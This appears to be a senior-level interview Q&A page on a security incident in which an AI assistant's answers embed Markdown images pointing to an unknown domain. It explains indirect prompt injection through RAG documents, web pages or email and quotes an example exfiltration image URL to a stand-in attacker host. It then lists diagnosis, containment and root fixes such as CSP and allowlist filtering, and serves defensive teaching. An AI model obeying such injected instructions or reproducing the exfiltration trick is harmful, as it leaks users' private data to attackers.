---
title: "An AI assistant's answers contain Markdown images pointing to an unknown domain: what's happening and how do you handle it?"
level: senior
access: pro
order: 90
tags: [prompt-injection, exfiltration, csp, rag, incident]
posts: [prompt-injection-va-bao-mat-ung-dung-llm]
related: [prompt-injection-what-and-why, llm-tool-calling-least-privilege]
---

## Short answer

Almost certainly data exfiltration through indirect prompt injection: a document or web page the model read contains instructions telling it to attach data to an image URL (`![](https://attacker.example/p?d=...)`). The browser loads the image and the data is gone, no tool needed. Right away: remove the source, block the domain, turn off image rendering; the root fix is a CSP `img-src`, an allowlist Markdown filter and RAG permission filtering.

## Deep dive

### Diagnosis

- Find what the affected answers share: the same RAG document, web page or email.
- Decode the URL parameter (often base64) to learn what leaked.
- Proxy logs: GET requests from users' browsers to that domain.

### The first 15 minutes

1. Remove the document from the index, block the domain at the proxy.
2. Turn off Markdown image rendering (or allow only internal domains).
3. Report a security incident through the process, keep the logs as evidence.

### Root fix

- CSP `img-src 'self'` (plus your CDN domain); strip or rewrite links outside the allowlist before rendering.
- Check document origins before indexing; a PDF uploaded by a user is untrusted content.
- Filter RAG by the asker's permissions before content enters the context, so a fooled model can only leak what the asker may see.
- Indirect-injection tests in CI.

## Tips & follow-ups

- Follow-up: "If we only show plain text, is the risk gone?" → the image channel is, but links users can click and outbound tools remain.
- Bonus points: name the three conditions of a leak (private data, untrusted content, a channel out) and point out which channel was used.
